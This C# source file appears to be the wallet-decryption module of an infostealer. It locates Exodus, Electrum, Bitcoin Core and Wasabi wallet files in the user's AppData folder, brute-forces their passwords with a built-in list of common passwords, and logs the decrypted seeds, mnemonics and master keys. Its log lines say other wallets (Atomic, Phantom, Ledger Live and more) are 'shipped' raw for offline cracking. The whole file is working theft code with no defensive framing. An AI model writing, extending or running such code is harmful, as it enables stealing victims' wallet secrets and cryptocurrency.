// Wallet vault decryption: embedded wordlist first, hashcat line always emitted by wallets.cs.
using System;
using System.Collections.Generic;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;

static class WC {
    static readonly string[] Builtin = {
        "", "password", "Password1", "Password123", "password123", "123456", "12345678", "123456789",
        "qwerty", "qwerty123", "abc123", "letmein", "admin", "changeme", "secret", "wallet",
        "metamask", "MetaMask", "crypto", "bitcoin", "ethereum", "monero", "seed", "trustno1",
        "iloveyou", "welcome", "welcome1", "dragon", "monkey", "master", "sunshine", "princess",
        "football", "baseball", "superman", "shadow", "michael", "jennifer", "computer", "internet"
    };

    public static List<string> Words() {
        List<string> w = new List<string>();
        w.Add("");
        try {
            Dictionary<string, string> c = H.Cfg();
            string s;
            if (c.TryGetValue("pw", out s))
                foreach (string x in s.Split(',')) { string t = x.Trim(); if (t.Length > 0) w.Add(t); }
        } catch { }
        foreach (string b in Builtin) if (!w.Contains(b)) w.Add(b);
        return w;
    }

    static byte[] Hex(string s) {
        if (s == null) return null;
        s = s.Trim(); if (s.Length == 0 || s.Length % 2 != 0) return null;
        byte[] r = new byte[s.Length / 2];
        for (int i = 0; i < r.Length; i++) {
            int a = Nib(s[2 * i]), b = Nib(s[2 * i + 1]);
            if (a < 0 || b < 0) return null;
            r[i] = (byte)((a << 4) | b);
        }
        return r;
    }
    static int Nib(char c) {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return -1;
    }
    static string HexStr(byte[] b) {
        StringBuilder s = new StringBuilder(b.Length * 2);
        foreach (byte x in b) s.Append(x.ToString("x2"));
        return s.ToString();
    }

    static byte[] Pbkdf2(byte[] pw, byte[] salt, int iters, int len, bool sha256) {
        int hLen = sha256 ? 32 : 20;
        int blocks = (len + hLen - 1) / hLen;
        byte[] dk = new byte[blocks * hLen];
        for (int i = 1; i <= blocks; i++) {
            byte[] be = new byte[] { (byte)(i >> 24), (byte)(i >> 16), (byte)(i >> 8), (byte)i };
            byte[] u, t;
            using (HMAC h = sha256 ? (HMAC)new HMACSHA256(pw) : new HMACSHA1(pw)) {
                u = h.ComputeHash(Cat(salt, be));
                t = (byte[])u.Clone();
                for (int j = 1; j < iters; j++) {
                    u = h.ComputeHash(u);
                    for (int k = 0; k < hLen; k++) t[k] ^= u[k];
                }
            }
            Buffer.BlockCopy(t, 0, dk, (i - 1) * hLen, hLen);
        }
        byte[] r = new byte[len];
        Buffer.BlockCopy(dk, 0, r, 0, len);
        return r;
    }

    static byte[] Cat(byte[] a, byte[] b) {
        byte[] r = new byte[a.Length + b.Length];
        Buffer.BlockCopy(a, 0, r, 0, a.Length); Buffer.BlockCopy(b, 0, r, a.Length, b.Length); return r;
    }

    static byte[] Aes(byte[] key, byte[] iv, byte[] ct, bool pad) {
        using (Aes a = Aes.Create()) {
            a.Mode = CipherMode.CBC; a.Padding = pad ? PaddingMode.PKCS7 : PaddingMode.None;
            a.Key = key; a.IV = iv;
            using (ICryptoTransform x = a.CreateDecryptor()) return x.TransformFinalBlock(ct, 0, ct.Length);
        }
    }

    static string AsJson(byte[] k, byte[] iv, byte[] ct) {
        try {
            string s = Encoding.UTF8.GetString(Aes(k, iv, ct, true));
            return s.IndexOf("\"data\"", StringComparison.OrdinalIgnoreCase) >= 0
                || s.IndexOf("\"vault\"", StringComparison.OrdinalIgnoreCase) >= 0
                || s.IndexOf("\"seed\"", StringComparison.OrdinalIgnoreCase) >= 0 ? s : null;
        } catch { return null; }
    }

    public static void MetaMask(string br, string prof, string saltHex, string ivHex, string dataHex, StringBuilder log) {
        byte[] salt = Hex(saltHex), iv = Hex(ivHex), data = Hex(dataHex);
        if (salt == null || iv == null || data == null || iv.Length != 16) return;
        foreach (string pw in Words()) {
            byte[] dk = Pbkdf2(Encoding.UTF8.GetBytes(pw), salt, 10000, 64, true);
            byte[] k = new byte[32]; Buffer.BlockCopy(dk, 0, k, 0, 32);
            string j = AsJson(k, iv, data);
            if (j == null) continue;
            log.AppendLine("[metamask-crack] " + br + "/" + prof + " pw=" + (pw.Length == 0 ? "(none)" : pw));
            log.AppendLine("[metamask-vault] " + j);
            return;
        }
    }

    static void Exodus(string f, StringBuilder log) {
        if (!File.Exists(f)) return;
        string t; try { t = File.ReadAllText(f); } catch { return; }
        Match salt = Regex.Match(t, "\"salt\"\\s*:\\s*\"([0-9a-fA-F]+)\"");
        Match iv = Regex.Match(t, "\"iv\"\\s*:\\s*\"([0-9a-fA-F]+)\"");
        Match data = Regex.Match(t, "\"data\"\\s*:\\s*\"([0-9a-fA-F]+)\"");
        if (!salt.Success || !iv.Success || !data.Success) return;
        byte[] s = Hex(salt.Groups[1].Value), v = Hex(iv.Groups[1].Value), d = Hex(data.Groups[1].Value);
        if (s == null || v == null || d == null) return;

        foreach (string pw in Words()) {
            byte[] dk = Pbkdf2(Encoding.UTF8.GetBytes(pw), s, 10000, 64, true);
            byte[] k = new byte[32]; Buffer.BlockCopy(dk, 0, k, 0, 32);
            string j = AsJson(k, v, d);
            if (j == null) continue;
            log.AppendLine("[exodus] seed.seco pw=" + (pw.Length == 0 ? "(none)" : pw));
            Match seed = Regex.Match(j, "\"seed\"\\s*:\\s*\"([A-Za-z0-9+/=]+)\"");
            if (!seed.Success) { log.AppendLine("[exodus] " + j); return; }
            byte[] blob; try { blob = Convert.FromBase64String(seed.Groups[1].Value); } catch { return; }
            if (blob.Length <= 16) { log.AppendLine("[exodus] " + j); return; }
            byte[] biv = new byte[16]; Buffer.BlockCopy(blob, 0, biv, 0, 16);
            byte[] bct = new byte[blob.Length - 16]; Buffer.BlockCopy(blob, 16, bct, 0, bct.Length);
            try { log.AppendLine("[exodus:mnemonic] " + Encoding.UTF8.GetString(Aes(k, biv, bct, true))); } catch { }
            return;
        }
    }

    static void Electrum(string dir, StringBuilder log) {
        if (!Directory.Exists(dir)) return;
        foreach (string f in Directory.GetFiles(dir, "*.json")) {
            string t; try { t = File.ReadAllText(f); } catch { continue; }
            Match salt = Regex.Match(t, "\"salt\"\\s*:\\s*\"([0-9a-fA-F]+)\"");
            Match iv = Regex.Match(t, "\"iv\"\\s*:\\s*\"([0-9a-fA-F]+)\"");
            Match ct = Regex.Match(t, "\"ciphertext\"\\s*:\\s*\"([0-9a-fA-F]+)\"");
            Match hash = Regex.Match(t, "\"pw_hash\"\\s*:\\s*\"([0-9a-fA-F]+)\"");
            if (!salt.Success || !iv.Success || !ct.Success) continue;
            byte[] s = Hex(salt.Groups[1].Value), v = Hex(iv.Groups[1].Value), c = Hex(ct.Groups[1].Value);
            if (s == null || v == null || c == null) continue;

            foreach (string pw in Words()) {
                byte[] pwb = Encoding.UTF8.GetBytes(pw);
                if (hash.Success) {
                    byte[] h; using (SHA1 sh = SHA1.Create()) h = sh.ComputeHash(pwb);
                    if (HexStr(h) != hash.Groups[1].Value.ToLowerInvariant()) continue;
                }
                byte[] key; using (SHA256 sh = SHA256.Create()) key = sh.ComputeHash(Cat(pwb, s));
                try {
                    log.AppendLine("[electrum] " + Path.GetFileName(f) + " pw=" + (pw.Length == 0 ? "(none)" : pw));
                    log.AppendLine("[electrum:seed] " + Encoding.UTF8.GetString(Aes(key, v, c, true)));
                    break;
                } catch { }
            }
        }
    }

    static byte[] CoreHash(byte[] pw, byte[] salt) {
        byte[] h;
        using (SHA512 s = SHA512.Create()) h = s.ComputeHash(Cat(pw, salt));
        using (SHA512 s = SHA512.Create())
            for (int i = 0; i < 250000; i++) h = s.ComputeHash(Cat(h, salt));
        return h;
    }

    static void Core(string dir, StringBuilder log) {
        List<string> dats = new List<string>();
        string w = Path.Combine(dir, "wallet.dat");
        if (File.Exists(w)) dats.Add(w);
        string ws = Path.Combine(dir, "wallets");
        if (Directory.Exists(ws))
            foreach (string d in Directory.GetDirectories(ws)) {
                string p = Path.Combine(d, "wallet.dat");
                if (File.Exists(p)) dats.Add(p);
            }
        foreach (string f in dats) CrackCore(f, log);
    }

    static void CrackCore(string path, StringBuilder log) {
        byte[] b;
        try { b = File.ReadAllBytes(path); } catch { return; }

        List<int> cand = new List<int>();
        for (int o = 0; o + 57 <= b.Length; o++)
            if (b[o + 8] == 0x30) cand.Add(o);

        foreach (int o in cand) {
            byte[] salt = new byte[8]; Buffer.BlockCopy(b, o, salt, 0, 8);
            byte[] enc = new byte[48]; Buffer.BlockCopy(b, o + 9, enc, 0, 48);
            foreach (string pw in Words()) {
                byte[] dk = CoreHash(Encoding.UTF8.GetBytes(pw), salt);
                byte[] key = new byte[32], iv = new byte[16];
                Buffer.BlockCopy(dk, 0, key, 0, 32); Buffer.BlockCopy(dk, 32, iv, 0, 16);
                byte[] pt;
                try { pt = Aes(key, iv, enc, false); } catch { continue; }
                bool ok = true;
                for (int i = 0; i < 8; i++) if (pt[i] != salt[i]) { ok = false; break; }
                if (!ok) continue;
                byte[] mk = new byte[32]; Buffer.BlockCopy(pt, 8, mk, 0, 32);
                log.AppendLine("[bitcoin-core] " + Path.GetFileName(path) + " pw=" + (pw.Length == 0 ? "(none)" : pw));
                log.AppendLine("[bitcoin-core:mkey] " + HexStr(mk));
                return;
            }
        }
    }

    static void Wasabi(string dir, StringBuilder log) {
        if (!Directory.Exists(dir)) return;
        foreach (string f in Directory.GetFiles(dir, "*.json")) {
            string t; try { t = File.ReadAllText(f); } catch { continue; }
            Match sec = Regex.Match(t, "\"EncryptedSecret\"\\s*:\\s*\"([A-Za-z0-9+/=]+)\"");
            Match salt = Regex.Match(t, "\"Salt\"\\s*:\\s*\"([A-Za-z0-9+/=]+)\"");
            if (!sec.Success || !salt.Success) continue;
            byte[] s, c;
            try { s = Convert.FromBase64String(salt.Groups[1].Value); c = Convert.FromBase64String(sec.Groups[1].Value); } catch { continue; }
            foreach (string pw in Words()) {
                byte[] dk = Pbkdf2(Encoding.UTF8.GetBytes(pw), s, 10000, 32, true);
                byte[] iv = new byte[16];
                string j = AsJson(dk, iv, c);
                if (j == null) continue;
                log.AppendLine("[wasabi] " + Path.GetFileName(f) + " pw=" + (pw.Length == 0 ? "(none)" : pw));
                log.AppendLine("[wasabi:secret] " + j);
                break;
            }
        }
    }

    public static void Run(List<string[]> files, List<string[]> dirs, StringBuilder log) {
        string ro = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        log.AppendLine("=== WALLET DECRYPT ===");
        try { Exodus(Path.Combine(ro, "Exodus", "exodus.wallet", "seed.seco"), log); } catch { }
        try { Electrum(Path.Combine(ro, "Electrum", "wallets"), log); } catch { }
        try { Core(Path.Combine(ro, "Bitcoin"), log); } catch { }
        try { Wasabi(Path.Combine(ro, "WalletWasabi", "Client", "Wallets"), log); } catch { }

        string[][] rest = {
            new string[] { Path.Combine(ro, "Atomic"), "Atomic" },
            new string[] { Path.Combine(ro, "Sparrow"), "Sparrow" },
            new string[] { Path.Combine(ro, "Phantom"), "Phantom" },
            new string[] { Path.Combine(ro, "bitmonero"), "Monero" },
            new string[] { Path.Combine(ro, "Ledger Live"), "LedgerLive" }
        };
        foreach (string[] r in rest)
            if (Directory.Exists(r[0]))
                log.AppendLine("[wallet:" + r[1] + "] raw shipped, params differ -> offline");
    }
}
